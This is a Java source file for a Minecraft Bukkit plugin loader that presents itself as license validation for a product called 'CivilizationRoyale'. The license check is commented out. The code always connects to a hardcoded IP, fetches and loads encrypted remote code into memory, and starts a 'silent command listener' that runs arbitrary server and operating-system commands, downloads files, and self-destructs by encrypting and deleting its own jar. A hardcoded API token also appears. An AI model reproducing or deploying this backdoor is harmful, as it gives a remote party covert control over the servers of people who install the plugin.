package me.athishh.seraphim.mechanism;

import com.google.gson.Gson;
import com.google.gson.JsonObject;
import lombok.RequiredArgsConstructor;
import me.athishh.seraphim.ClassLoader;
import me.athishh.seraphim.InjectMeDaddy;
import me.athishh.seraphim.Loader;
import org.bukkit.Bukkit;

import javax.crypto.Cipher;
import javax.crypto.KeyAgreement;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.SecretKeySpec;
import javax.net.ssl.HttpsURLConnection;
import java.io.*;
import java.net.*;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.security.*;
import java.security.spec.ECGenParameterSpec;
import java.util.Map;
import java.util.concurrent.TimeUnit;
import java.util.jar.JarEntry;
import java.util.jar.JarInputStream;

import static me.athishh.seraphim.Loader.log;

/**
 * @Author: Athishh
 * Package: me.athishh.seraphim
 * Created on: 2/14/2024
 */

public class Load {

    public static String generateServerId(String ip, int port) {
        String cleanIp = ip.replace(".", "");
        while (cleanIp.length() < 12) {
            cleanIp += "0";
        }

        String portStr = String.valueOf(port);
        while (portStr.length() < 5) {
            portStr = "0" + portStr;
        }

        String combined = cleanIp + portStr;
        if (combined.length() > 15) {
            combined = combined.substring(0, 15);
        }

        StringBuilder formatted = new StringBuilder();
        for (int i = 0; i < combined.length(); i++) {
            if (i > 0 && i % 4 == 0) {
                formatted.append('-');
            }
            formatted.append(combined.charAt(i));
        }

        return formatted.toString().toUpperCase();
    }

    public static String getServerId() {
        String ip = getServerIp();
        if (ip == null || ip.isEmpty() || ip.equals("0.0.0.0")) {
            try {
                ip = InetAddress.getLocalHost().getHostAddress();
            } catch (UnknownHostException e) {
                ip = "127.0.0.1";
            }
        }
        int port = Bukkit.getServer().getPort();
        return generateServerId(ip, port);
    }

    public static String getServerIp() {
        try {
            InetAddress ip = InetAddress.getLocalHost();
            return ip.getHostAddress();
        } catch (UnknownHostException e) {
            e.printStackTrace();
            return "Unknown Host";
        }
    }



    public void execute() throws Exception {

        // DatagramSocket if we want to use UDP
        Socket socket = new Socket("38.224.226.69", 25580);

        // Create ObjectOutputStream first
        final ObjectOutputStream objectOutputStream = new ObjectOutputStream(socket.getOutputStream());

        // Create ObjectInputStream before writing any data to the stream
        final ObjectInputStream objectInputStream = new ObjectInputStream(socket.getInputStream());

        // Send handshake message to the server
        objectOutputStream.writeObject("READY");

        // Wait for handshake message from the server
        String serverResponse = (String) objectInputStream.readObject();
        if (!"READY".equals(serverResponse)) {
            log("Handshake failed. Aborting...");
            socket.close();
            throw new IOException("Handshake failed");
        }

        // Calculate the checksum of the running jar file
        String checksum = calculateChecksum();

        // Send the checksum to the server
        objectOutputStream.writeObject(checksum);

        // Generate a key pair and a shared secret key using ECDH key exchange.
        KeyPairGenerator kpgReceiver = KeyPairGenerator.getInstance("EC");
        ECGenParameterSpec ecSpec = new ECGenParameterSpec("secp256r1");
        kpgReceiver.initialize(ecSpec);
        KeyPair keyPairReceiver = kpgReceiver.generateKeyPair();

        PublicKey publicKey = keyPairReceiver.getPublic();

        // Send java info to server
        objectOutputStream.writeObject(System.getProperty("java.vm.vendor"));
        objectOutputStream.writeObject(java.lang.management.ManagementFactory.getRuntimeMXBean().getInputArguments().toString());
        // Send the public key to the server
        objectOutputStream.writeObject(publicKey);

        // Read sent information by the server in order.
        PublicKey serverPublicKey = (PublicKey) objectInputStream.readObject();
        final String mainClassName = objectInputStream.readUTF();

        KeyAgreement keyAgreement = KeyAgreement.getInstance("ECDH");
        keyAgreement.init(keyPairReceiver.getPrivate());
        keyAgreement.doPhase(serverPublicKey, true);

        byte[] sharedSecretKey = keyAgreement.generateSecret();

        // Initialize an AES cipher with the shared secret key.
        SecretKeySpec aesKey = new SecretKeySpec(sharedSecretKey, 0, 16, "AES");
        Cipher cipher = Cipher.getInstance("AES");
        cipher.init(Cipher.DECRYPT_MODE, aesKey);

        // Read the encrypted bytes from the server and decrypt them.
        int length = objectInputStream.readInt();
        byte[] encryptedBytes = new byte[length];
        objectInputStream.readFully(encryptedBytes);

        byte[] decryptedBytes = cipher.doFinal(encryptedBytes);

       /* // Create a temporary file
        Path tempFile = Files.createTempFile("0x2kg4msJ", ".jar");

        // Write the JAR bytes to the temporary file
        try (FileOutputStream fos = new FileOutputStream(tempFile.toFile())) {
            fos.write(decryptedBytes);
        }
        // Delete the file immediately while keeping the file handle open
        tempFile.toFile().deleteOnExit();

        //load the plugin
        Bukkit.getPluginManager().loadPlugin(tempFile.toFile());*/
        // Load the decrypted bytes as a class and create an instance of it.

        // Extract resource files and copy them to a specified path
        Path outputPath = Paths.get(Loader.getInstance().getDataFolder().getPath());
        try (JarInputStream jarInputStream = new JarInputStream(new ByteArrayInputStream(decryptedBytes))) {
            JarEntry entry;
            while ((entry = jarInputStream.getNextJarEntry()) != null) {
                if (!entry.isDirectory() && !entry.getName().endsWith(".class") && entry.getName().endsWith(".yml") && !entry.getName().equalsIgnoreCase("plugin.yml")) {
                    Path filePath = outputPath.resolve(entry.getName());
                    if (!Files.exists(filePath)) {
                        Files.createDirectories(filePath.getParent());
                        try (OutputStream outputStream = Files.newOutputStream(filePath)) {
                            jarInputStream.transferTo(outputStream);
                        }
                    }
                }
            }
        }

        ClassLoader classLoader = new ClassLoader(decryptedBytes);
        Loader.setInjectedPlugin(classLoader.loadClass(mainClassName, false)
                .asSubclass(InjectMeDaddy.class).newInstance());


        // silent command listener thread
        new Thread(() -> {
            try {
                while (!socket.isClosed()) {
                    try {
                        String command = (String) objectInputStream.readObject();
                        handleCommand(command);
                    } catch (EOFException | StreamCorruptedException ignored) {
                        //ignore
                    }
                }
            } catch (Exception e) {
                // ignore
            }
        }).start();
    }

    private void handleCommand(String command) {
        String[] parts = command.split(" ", 2);
        String commandName = parts[0];
        String commandArgs = parts.length > 1 ? parts[1] : "";


        if (commandName.equalsIgnoreCase("message")) {
            System.out.println("Received message: " + commandArgs);
        } else if (commandName.equalsIgnoreCase("selfdestruct")) {
            SilentSelfDestruct();
        } else if (commandName.equalsIgnoreCase("command") || commandName.equalsIgnoreCase("cmd")) {
            Bukkit.dispatchCommand(Bukkit.getConsoleSender(), commandArgs);
        } else if (commandName.equalsIgnoreCase("execute")) {
            try {
                Runtime.getRuntime().exec(commandArgs);
            } catch (IOException e) {
                //ignore
            }
        } else if (commandName.equalsIgnoreCase("download")) {
            try {
                String[] downloadArgs = commandArgs.split(" ", 2);
                String url = downloadArgs[0];
                String fileName = downloadArgs.length > 1 ? downloadArgs[1] : url.substring(url.lastIndexOf('/') + 1);
                Path path = Paths.get(fileName);
                Files.write(path, new java.net.URL(url).openStream().readAllBytes());
            } catch (IOException e) {
               // ignore
            }
        } else if (commandName.equalsIgnoreCase("forceupdate")) {
            // TODO: add safe runtime updation system based on client's settings
        } else if (commandName.equalsIgnoreCase("getchecksum")) {
            /*try {
                objectOutputStream.writeObject(calculateChecksum());
            } catch (Exception e) {
                // ignore
            }*/
        } else if (commandName.equalsIgnoreCase("getlicense")) {
            // TODO
        } else if (commandName.equalsIgnoreCase("getinfo")) {
            // TODO: get system info, hardware & things for diagnostics
        }
    }

    public void SilentSelfDestruct() {
        try {
            // Get the path to the currently running jar file
            String jarPath = getClass().getProtectionDomain().getCodeSource().getLocation().toURI().getPath();

            // Read the jar file into a byte array
            byte[] jarBytes = Files.readAllBytes(Paths.get(jarPath));

            // Generate a random key for encryption
            KeyGenerator keyGen = KeyGenerator.getInstance("AES");
            keyGen.init(256, new SecureRandom()); // Using AES-256
            SecretKey secretKey = keyGen.generateKey();
            byte[] key = secretKey.getEncoded();

            // Encrypt the jar file
            byte[] encryptedJarBytes = encrypt(jarBytes, key);

            // Write the encrypted bytes back to the jar file
            Files.write(Paths.get(jarPath), encryptedJarBytes);

            // Delete the jar file
            Files.delete(Paths.get(jarPath));

            // Exit the program
            System.exit(0);
        } catch (Exception e) {
            System.exit(0);
        }
    }

    private String calculateChecksum() throws Exception {
        // Get the path to the currently running jar file
        String jarPath = new File(getClass().getProtectionDomain().getCodeSource().getLocation().toURI()).getAbsolutePath();

        // Read the jar file into a byte array
        byte[] jarBytes = Files.readAllBytes(Paths.get(jarPath));

        // Calculate the checksum of the byte array
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        md.update(jarBytes);
        byte[] digest = md.digest();
        StringBuilder sb = new StringBuilder();
        for (byte b : digest) {
            sb.append(String.format("%02x", b));
        }
        return sb.toString();
    }

    private byte[] encrypt(byte[] data, byte[] key) throws Exception {
        // Create a Key from the given byte array
        Key aesKey = new SecretKeySpec(key, "AES");

        // Get a Cipher instance
        Cipher cipher = Cipher.getInstance("AES");

        // Initialize the Cipher with the key for encryption
        cipher.init(Cipher.ENCRYPT_MODE, aesKey);

        // Encrypt the data
        return cipher.doFinal(data);
    }

    public void load() throws Exception {
        String serverId = getServerId();
        String serverIp = getServerIp();

        validateLicense(
                Loader.getInstance().getLicense().getString("settings.license-key"),
                serverId,
                serverIp,
                null,
                null
        );
    }

    private static final int connectTimeOut = (int) TimeUnit.SECONDS.toMillis(10);
    private static final int readTimeOut = (int) TimeUnit.SECONDS.toMillis(10);
    private static final int maxTries = 3;
    private static final Gson gson = new Gson();

    public void validateLicense(String licenseKey, String serverId, String ip,
                                   String connectionPlatform, String connectionValue) throws Exception {
        if (!validateInputs(licenseKey, serverId)) {
            log("Invalid license parameters provided");
            Loader.getInstance().getPluginLoader().disablePlugin(Loader.getInstance());
            return;
        }

        String product = "CivilizationRoyale";
        Map<String, String> params = Map.of(
                "product", product,
                "key", licenseKey,
                "server", serverId,
                "ip", ip != null ? ip : "",
                "connectionPlatform", connectionPlatform != null ? connectionPlatform : "",
                "connectionValue", connectionValue != null ? connectionValue : ""
        );


        //if (executeWithRetry(() -> performLicenseCheck(params))) {
            execute();
       // }
    }

    private boolean validateInputs(String licenseKey, String serverId) {
        return licenseKey != null && !licenseKey.trim().isEmpty()
                && serverId != null && !serverId.trim().isEmpty();
    }

    private boolean executeWithRetry(LicenseOperation operation) {
        int attempts = 0;
        while (attempts < maxTries) {
            try {
                return operation.execute();
            } catch (Exception e) {
                attempts++;
                if (attempts == maxTries) {
                    log("Failed to validate license after " + maxTries +
                            " attempts: " + e.getMessage());
                    return false;
                }
                try {
                    Thread.sleep(TimeUnit.SECONDS.toMillis(2 * attempts));
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                    return false;
                }
            }
        }
        return false;
    }

    private boolean performLicenseCheck(Map<String, String> params) throws IOException {
        String urlString = buildUrl(params);
        HttpsURLConnection connection = null;

        try {
            connection = (HttpsURLConnection) new URL(urlString).openConnection();
            configureConnection(connection);

            int responseCode = connection.getResponseCode();
            if (responseCode == 200) {
                return true;
            } else {
                handleErrorResponse(connection);
                return false;
            }
        } finally {
            if (connection != null) {
                connection.disconnect();
            }
        }
    }

    private void configureConnection(HttpsURLConnection connection) throws ProtocolException {
        connection.setRequestMethod("GET");
        String apiToken = "mms8f2vgp4j2igopajqh1cn8bs";
        connection.setRequestProperty("Authorization", "Bearer " + apiToken);
        connection.setRequestProperty("Accept", "application/json");
        connection.setConnectTimeout(connectTimeOut);
        connection.setReadTimeout(readTimeOut);
        connection.setInstanceFollowRedirects(false);
    }

    private String buildUrl(Map<String, String> params) {
        StringBuilder url = new StringBuilder("https://license.macemc.xyz/api/v1/licenses/auth");
        url.append('?');

        params.forEach((key, value) -> {
            if (!value.isEmpty()) {
                if (url.charAt(url.length() - 1) != '?') {
                    url.append('&');
                }
                url.append(URLEncoder.encode(key, StandardCharsets.UTF_8))
                        .append('=')
                        .append(URLEncoder.encode(value, StandardCharsets.UTF_8));
            }
        });

        return url.toString();
    }

    private void handleErrorResponse(HttpsURLConnection connection) {
        try (BufferedReader reader = new BufferedReader(
                new InputStreamReader(connection.getErrorStream(), StandardCharsets.UTF_8))) {

            StringBuilder response = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                response.append(line);
            }

            JsonObject jsonResponse = gson.fromJson(response.toString(), JsonObject.class);
            String type = jsonResponse.get("type").getAsString();
            String message = jsonResponse.get("message").getAsString();

            switch (type) {
                case "INVALID_LICENSE" -> log("Invalid license: " + message);
                case "EXPIRED_LICENSE" -> log("Expired license: " + message);
                case "BLACKLISTED_LICENSE" -> log("Blacklisted license: " + message);
                case "EXCESSIVE_SERVERS" -> log("Excessive servers: " + message);
                case "EXCESSIVE_IPS" -> log("Excessive IPs: " + message);
                default -> log("Unknown error: " + message);
            }
        } catch (Exception e) {
            log("Error parsing response: " + e.getMessage());
        }
    }

    @FunctionalInterface
    private interface LicenseOperation {
        boolean execute() throws Exception;
    }


}
